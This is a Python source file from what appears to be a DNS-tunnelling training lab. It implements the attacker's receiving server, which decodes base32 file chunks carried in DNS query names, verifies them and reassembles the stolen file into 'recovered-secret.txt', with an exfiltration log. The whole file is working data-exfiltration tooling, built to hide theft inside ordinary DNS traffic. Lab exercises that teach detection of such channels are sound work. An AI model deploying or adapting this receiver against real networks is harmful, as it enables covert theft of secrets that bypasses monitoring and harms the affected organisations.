#!/usr/bin/env python3
"""
tunnel_server.py - DNS tunnel receiver for the dns-tunnel lab (step 6).

This is the attacker's authoritative side, running on the evil-ns container. It
answers the queries that the resolver forwards for the attacker's sub-zone and
reassembles the file carried in the query names:

    <seq>.<total>.<session>.<checksum>.<data>.t.<assigned-domain>

The resolver (192.168.50.2) has a forward zone for "t.<assigned-domain>" pointing at
10.0.0.10 port 5353 (see resolver/_system/etc/bind/named.conf.local). The port is
5353 because BIND on evil-ns already owns :53 for the assigned zone's probe record;
the tunnel server therefore needs no root and does not conflict with named. The
victim's queries arrive from the resolver, never from the victim itself.

Wire format (one label group per query, left to right):

    seq       4+ decimal digits; 0000 is the manifest, 0001.. are data chunks
    total     number of data chunks in this transfer
    session   8 lower-case hex characters, one random value per run
    checksum  first 8 hex characters of SHA-256(payload)       (per-chunk check)
    data      base32(payload), lower case, '=' padding removed

The manifest (seq = 0000) carries base32(SHA-256(whole file)) as its payload. The
server decodes every label, checks each per-chunk checksum, reassembles the
chunks in sequence order, and then compares the SHA-256 of the result with the
manifest. On completion it writes the recovered file (~/recovered-secret.txt)
and an exfil.log line with the session id, COMPLETE, byte count and hash:

    2026-12-09T12:34:56.789Z session=4f2a9c11 COMPLETE chunks=16 bytes=315 \
        sha256=... digest_match=YES file=/home/ubuntu/recovered-secret.txt

The log defaults to /var/log/dns-tunnel/exfil.log when that directory is
writable; otherwise it falls back to ~/exfil.log (the service runs as ubuntu and
normally cannot create a directory under /var/log).

Only the Python standard library and dnslib are used.

Usage:
    tunnel_server.py                          serve 10.0.0.10:5353
    tunnel_server.py --verbose                log every chunk as it arrives
    tunnel_server.py --domain sync-cdn-123456.test
    tunnel_server.py --port 5353 --address 10.0.0.10
    tunnel_server.py --log /var/log/dns-tunnel/exfil.log
"""

import argparse
import base64
import hashlib
import os
import re
import socketserver
import sys
import threading
import time
from datetime import datetime, timezone
from pathlib import Path

try:
    from dnslib import A, DNSRecord, RR, TXT
except ImportError:
    sys.exit("dnslib is missing (pip3 install dnslib)")

HERE = Path(__file__).resolve().parent
SESSION_RE = re.compile(r"^[0-9a-f]{8}$")
CHECKSUM_RE = re.compile(r"^[0-9a-f]{8}$")
MAX_CHUNKS = 9999
MAX_QNAME = 253
RCODE_NOERROR = 0
RCODE_SERVFAIL = 2
RCODE_NXDOMAIN = 3
LOG_LOCK = threading.Lock()


# ---------- encoding helpers ----------

def utc():
    return datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%S.%f")[:-3] + "Z"


def b32d(text):
    """Decode the lower-case, unpadded base32 used in query labels."""
    text = text.upper()
    pad = (-len(text)) % 8
    return base64.b32decode(text + "=" * pad)


def checksum8(data):
    return hashlib.sha256(data).hexdigest()[:8]


def read_text(path, what):
    try:
        return Path(path).read_text(encoding="utf-8").strip()
    except OSError as error:
        sys.exit("cannot read %s (%s): %s" % (what, path, error))


def open_log(path, fallback):
    """Open exfil.log; use the fallback when the requested directory is not
    writable (the service runs as the unprivileged lab user)."""
    for candidate in (path, fallback):
        try:
            target = Path(candidate)
            target.parent.mkdir(parents=True, exist_ok=True)
            handle = open(target, "a", buffering=1)
            return handle, target
        except OSError:
            continue
    sys.exit("cannot open a log file at %s or %s" % (path, fallback))


# ---------- transfer state ----------

class Session:
    """Chunks received for one client session, keyed by sequence number."""

    def __init__(self, session_id):
        self.id = session_id
        self.total = None          # from the manifest or the first data chunk
        self.digest = None         # expected SHA-256 from the manifest (32 bytes)
        self.chunks = {}           # seq (1..total) -> bytes
        self.first_seen = time.time()
        self.last_seen = self.first_seen
        self.complete = False


class Store:
    """Thread-safe reassembly of all active sessions."""

    def __init__(self, suffix, log, out_path, session_ttl, verbose):
        self.suffix = suffix
        self.log = log
        self.out_path = Path(out_path)
        self.session_ttl = session_ttl
        self.verbose = verbose
        self.sessions = {}
        self.lock = threading.Lock()
        self.counter = 0

    def process(self, qname, qtype):
        """Handle one query; return the DNS rcode for the reply."""
        name = qname.rstrip(".").lower()
        if not name.endswith("." + self.suffix):
            self.log("IGNORE qname=%s (outside %s)" % (name, self.suffix))
            return RCODE_NXDOMAIN
        if len(name) > MAX_QNAME:
            self.log("MALFORMED qname too long (%d)" % len(name))
            return RCODE_NOERROR

        prefix = name[:-(len(self.suffix) + 1)]
        parts = prefix.split(".")
        if len(parts) < 5:
            self.log("MALFORMED qname=%s (need seq.total.session.checksum.data)" % name)
            return RCODE_NOERROR

        # The data field may span several labels when the client uses large
        # chunks; join it back together before decoding.
        seq_text, total_text, session, checksum = parts[:4]
        payload_text = "".join(parts[4:])
        try:
            seq, total = int(seq_text), int(total_text)
        except ValueError:
            self.log("MALFORMED qname=%s (seq/total not numeric)" % name)
            return RCODE_NOERROR
        if not SESSION_RE.match(session) or not CHECKSUM_RE.match(checksum):
            self.log("MALFORMED qname=%s (bad session or checksum)" % name)
            return RCODE_NOERROR
        if total < 1 or total > MAX_CHUNKS or seq < 0 or seq > total:
            self.log("MALFORMED qname=%s (seq=%d total=%d)" % (name, seq, total))
            return RCODE_NOERROR

        try:
            payload = b32d(payload_text)
        except Exception:
            self.log("MALFORMED session=%s seq=%d (bad base32)" % (session, seq))
            return RCODE_NOERROR
        if checksum8(payload) != checksum:
            # Tell the client to retry this query: its payload was corrupted.
            self.log("BAD_CHECKSUM session=%s seq=%d got=%s expected=%s"
                     % (session, seq, checksum, checksum8(payload)))
            return RCODE_SERVFAIL

        with self.lock:
            state = self.sessions.get(session)
            if state is None:
                state = self.sessions[session] = Session(session)
                self.log("NEW session=%s client-visible-qtype=%s" % (session, qtype))
            state.last_seen = time.time()

            if seq == 0:
                self._manifest(state, payload, total)
            else:
                self._chunk(state, seq, total, payload)

            self._maybe_complete(state)
            self.counter += 1
            if self.counter % 200 == 0:
                self._prune()
        return RCODE_NOERROR

    def _manifest(self, state, payload, total):
        if len(payload) != 32:
            self.log("BAD_MANIFEST session=%s digest_bytes=%d (expected 32)"
                     % (state.id, len(payload)))
            return
        if state.digest is not None and state.digest != payload:
            self.log("CONFLICT session=%s manifest reconfigured" % state.id)
        if state.total is not None and state.total != total:
            self.log("CONFLICT session=%s total %d -> %d" % (state.id, state.total, total))
        state.digest = payload
        state.total = total
        self.log("MANIFEST session=%s chunks=%d file_sha256=%s"
                 % (state.id, total, payload.hex()))

    def _chunk(self, state, seq, total, payload):
        if state.total is None:
            state.total = total
        elif state.total != total:
            self.log("CONFLICT session=%s total %d != %d" % (state.id, state.total, total))
        if not payload:
            self.log("MALFORMED session=%s seq=%d (empty chunk)" % (state.id, seq))
            return
        old = state.chunks.get(seq)
        if old is not None:
            if old != payload:
                self.log("CONFLICT session=%s seq=%d duplicate differs" % (state.id, seq))
            elif self.verbose:
                self.log("DUPLICATE session=%s seq=%d" % (state.id, seq))
            return
        state.chunks[seq] = payload
        if self.verbose:
            self.log("CHUNK session=%s seq=%d/%d bytes=%d"
                     % (state.id, seq, state.total, len(payload)))

    def _maybe_complete(self, state):
        if state.complete or state.digest is None or state.total is None:
            return
        if len(state.chunks) != state.total:
            return
        if any(seq not in state.chunks for seq in range(1, state.total + 1)):
            return

        data = b"".join(state.chunks[seq] for seq in range(1, state.total + 1))
        actual = hashlib.sha256(data).digest()
        match = actual == state.digest
        try:
            tmp = self.out_path.with_name(self.out_path.name + ".tmp")
            tmp.write_bytes(data)
            os.replace(tmp, self.out_path)
        except OSError as error:
            self.log("WRITE_FAILED session=%s file=%s error=%s"
                     % (state.id, self.out_path, error))
        state.complete = True
        self.log("session=%s COMPLETE chunks=%d bytes=%d sha256=%s digest_match=%s file=%s"
                 % (state.id, state.total, len(data), actual.hex(),
                    "YES" if match else "NO", self.out_path))

    def _prune(self):
        cutoff = time.time() - self.session_ttl
        for key in [k for k, v in self.sessions.items() if v.last_seen < cutoff]:
            del self.sessions[key]


# ---------- DNS server ----------

class Handler(socketserver.BaseRequestHandler):
    def handle(self):
        raw, sock = self.request
        try:
            request = DNSRecord.parse(raw)
        except Exception as error:
            self.server.store.log("MALFORMED packet from %s: %s"
                                  % (self.client_address[0], error))
            return
        if request.q is None:
            return

        reply = request.reply()
        reply.header.ra = 1
        reply.header.aa = 1
        qtype = request.q.qtype
        reply.header.rcode = self.server.store.process(str(request.q.qname), qtype)

        # Answer the two carry types with a harmless fixed record. TTL 0 keeps
        # the resolver from caching the answer: every chunk is a fresh lookup.
        if reply.header.rcode == RCODE_NOERROR:
            if qtype == 1:          # A
                reply.add_answer(RR(request.q.qname, 1, ttl=0,
                                    rdata=A(self.server.answer_a)))
            elif qtype == 16:       # TXT
                reply.add_answer(RR(request.q.qname, 16, ttl=0,
                                    rdata=TXT(self.server.answer_txt)))

        try:
            sock.sendto(reply.pack(), self.client_address)
        except OSError as error:
            self.server.store.log("SEND_FAILED to %s: %s"
                                  % (self.client_address[0], error))


class TunnelServer(socketserver.ThreadingUDPServer):
    allow_reuse_address = True
    daemon_threads = True


# ---------- main ----------

def main():
    ap = argparse.ArgumentParser(description="DNS tunnel receiver / reassembler")
    ap.add_argument("--address", default="10.0.0.10",
                    help="address to bind (default: 10.0.0.10)")
    ap.add_argument("--port", type=int, default=5353,
                    help="UDP port to bind (default: 5353; named owns 53)")
    ap.add_argument("--domain", default=None,
                    help="assigned domain; default: read --domain-file")
    ap.add_argument("--domain-file", default=str(HERE / "case-domain.txt"),
                    help="file holding the assigned domain")
    ap.add_argument("--log", default="/var/log/dns-tunnel/exfil.log",
                    help="exfil log (falls back to ~/exfil.log if not writable)")
    ap.add_argument("--out", default=str(HERE / "recovered-secret.txt"),
                    help="where to write the reassembled file")
    ap.add_argument("--answer-a", default="192.0.2.99",
                    help="A record sent for each tunnel query (TEST-NET-1)")
    ap.add_argument("--answer-txt", default="ok",
                    help="TXT string sent for each tunnel query")
    ap.add_argument("--session-ttl", type=float, default=3600,
                    help="seconds to keep an inactive session (default: 3600)")
    ap.add_argument("--verbose", action="store_true",
                    help="log each received chunk")
    a = ap.parse_args()

    if not 0 < a.port < 65536:
        ap.error("--port must be between 1 and 65535")
    if a.session_ttl <= 0:
        ap.error("--session-ttl must be positive")

    case_domain = (a.domain or read_text(a.domain_file, "assigned domain")).strip(".").lower()
    if not case_domain:
        sys.exit("assigned domain is empty")
    suffix = case_domain if case_domain.startswith("t.") else "t." + case_domain

    logfile, log_path = open_log(a.log, HERE / "exfil.log")
    store = Store(suffix, lambda message: _log(logfile, message),
                  a.out, a.session_ttl, a.verbose)
    store.log("start address=%s port=%d suffix=%s out=%s log=%s"
              % (a.address, a.port, suffix, a.out, log_path))

    try:
        server = TunnelServer((a.address, a.port), Handler)
    except OSError as error:
        store.log("BIND_FAILED address=%s port=%d error=%s"
                  % (a.address, a.port, error))
        sys.exit("cannot bind %s:%d: %s" % (a.address, a.port, error))
    server.store = store
    server.answer_a = a.answer_a
    server.answer_txt = a.answer_txt

    print("dns-tunnel server: %s:%d for %s (log %s)"
          % (a.address, a.port, suffix, log_path), flush=True)
    try:
        server.serve_forever()
    except KeyboardInterrupt:
        store.log("stop")
    finally:
        server.server_close()
        logfile.close()
    return 0


def _log(handle, message):
    """Write one timestamped line to stderr (journal) and the exfil log."""
    line = "%s %s" % (utc(), message)
    with LOG_LOCK:
        try:
            print(line, file=sys.stderr, flush=True)
        except OSError:
            pass
        handle.write(line + "\n")


if __name__ == "__main__":
    sys.exit(main())
